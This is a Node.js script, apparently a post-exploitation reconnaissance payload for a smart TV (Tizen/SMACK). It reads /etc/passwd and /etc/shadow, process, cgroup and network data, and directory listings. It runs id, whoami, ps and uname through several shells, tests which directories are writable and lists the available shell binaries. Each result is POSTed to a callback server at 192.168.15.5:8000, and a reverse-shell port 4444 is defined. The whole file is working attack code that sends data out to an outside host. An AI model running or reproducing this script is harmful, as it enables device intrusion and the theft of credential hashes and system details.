const net = require('net');
const fs = require('fs');
const http = require('http');
const { execSync, execFileSync } = require('child_process');

const PC_HOST = '192.168.15.5';
const HTTP_PORT = 8000;
const SHELL_PORT = 4444;

function sendData(action, data) {
    try {
        var postData = JSON.stringify(data);
        var req = http.request({
            hostname: PC_HOST, port: HTTP_PORT,
            path: '/callback?from=service&action=' + encodeURIComponent(action),
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(postData) }
        });
        req.on('error', function(){});
        req.write(postData);
        req.end();
    } catch(e) {}
}

sendData('v2_started', { time: new Date().toISOString() });

function tryRead(path) {
    try { return fs.readFileSync(path, 'utf8'); } catch(e) { return 'ERROR: ' + e.message; }
}

function tryReaddir(path) {
    try { return fs.readdirSync(path); } catch(e) { return 'ERROR: ' + e.message; }
}

function tryExec(cmd) {
    try { return execSync(cmd, { timeout: 3000 }).toString(); } catch(e) { return 'ERROR: ' + e.message; }
}

function tryExecFile(bin, args) {
    try { return execFileSync(bin, args || [], { timeout: 3000 }).toString(); } catch(e) { return 'ERROR: ' + e.message; }
}

// System enumeration
sendData('proc_self', {
    status: tryRead('/proc/self/status'),
    cmdline: tryRead('/proc/self/cmdline'),
    cgroup: tryRead('/proc/self/cgroup'),
    maps_head: tryRead('/proc/self/maps').substring(0, 2000)
});

sendData('system_files', {
    os_release: tryRead('/etc/os-release'),
    passwd: tryRead('/etc/passwd'),
    shadow: tryRead('/etc/shadow'),
    hostname: tryRead('/etc/hostname'),
    fstab: tryRead('/etc/fstab')
});

sendData('dirs', {
    root: tryReaddir('/'),
    usr_bin: tryReaddir('/usr/bin'),
    usr_sbin: tryReaddir('/usr/sbin'),
    sbin: tryReaddir('/sbin'),
    bin: tryReaddir('/bin'),
    tmp: tryReaddir('/tmp'),
    dev: tryReaddir('/dev'),
    home: tryReaddir('/home'),
    home_owner: tryReaddir('/home/owner')
});

// Try different shells and binaries
sendData('shell_attempts', {
    sh: tryExecFile('/bin/sh', ['-c', 'id']),
    bash: tryExecFile('/bin/bash', ['-c', 'id']),
    busybox: tryExecFile('/usr/bin/busybox', ['id']),
    busybox2: tryExecFile('/bin/busybox', ['id']),
    cat_passwd: tryExecFile('/bin/cat', ['/etc/passwd']),
    ls_root: tryExecFile('/bin/ls', ['-la', '/']),
    id: tryExecFile('/usr/bin/id'),
    whoami: tryExecFile('/usr/bin/whoami'),
    uname: tryExecFile('/bin/uname', ['-a']),
    ps: tryExecFile('/bin/ps', ['aux']),
});

// SMACK labels
sendData('smack', {
    self_current: tryRead('/proc/self/attr/current'),
    self_exec: tryRead('/proc/self/attr/exec'),
    smack_load: tryRead('/smack/load2'),
    smack_access: tryReaddir('/smack')
});

// Look for SUID binaries and interesting files
sendData('suid_search', {
    usr_bin_first50: tryReaddir('/usr/bin').slice(0, 50),
    usr_bin_next50: tryReaddir('/usr/bin').slice(50, 100),
    usr_sbin_first50: tryReaddir('/usr/sbin').slice(0, 50),
    opt: tryReaddir('/opt'),
    opt_usr: tryReaddir('/opt/usr'),
    opt_usr_bin: tryReaddir('/opt/usr/bin')
});

// Device nodes
sendData('devices', {
    dev_list: tryReaddir('/dev').slice(0, 60),
    dev_ntksys: tryRead('/proc/devices').substring(0, 1000)
});

// Network info
sendData('network', {
    resolv: tryRead('/etc/resolv.conf'),
    hosts: tryRead('/etc/hosts'),
    net_tcp: tryRead('/proc/net/tcp').substring(0, 2000),
    net_unix: tryRead('/proc/net/unix').substring(0, 2000)
});

// Writable directories test
var writeDirs = ['/', '/tmp', '/home/owner', '/home/owner/share', '/opt', '/usr/bin'];
var writeResults = {};
writeDirs.forEach(function(d) {
    try {
        var testFile = d + '/.tv_write_test';
        fs.writeFileSync(testFile, 'test');
        fs.unlinkSync(testFile);
        writeResults[d] = 'WRITABLE';
    } catch(e) {
        writeResults[d] = 'NOT WRITABLE: ' + e.message;
    }
});
sendData('writable_dirs', writeResults);

// Try to find and exec busybox or any available binary for shell
var shellBins = ['/bin/sh', '/bin/bash', '/bin/ash', '/bin/dash', '/usr/bin/bash',
    '/usr/bin/sh', '/system/bin/sh', '/usr/bin/busybox', '/bin/busybox',
    '/usr/sbin/telnetd', '/usr/bin/python', '/usr/bin/python3', '/usr/bin/perl',
    '/usr/bin/node', '/usr/bin/lua'];
var shellResults = {};
shellBins.forEach(function(bin) {
    try {
        fs.accessSync(bin, fs.constants.F_OK);
        var stat = fs.statSync(bin);
        shellResults[bin] = {
            exists: true,
            mode: '0' + (stat.mode & 0o7777).toString(8),
            uid: stat.uid,
            gid: stat.gid,
            size: stat.size
        };
    } catch(e) {
        shellResults[bin] = { exists: false };
    }
});
sendData('shell_binaries', shellResults);

sendData('v2_done', { time: new Date().toISOString() });
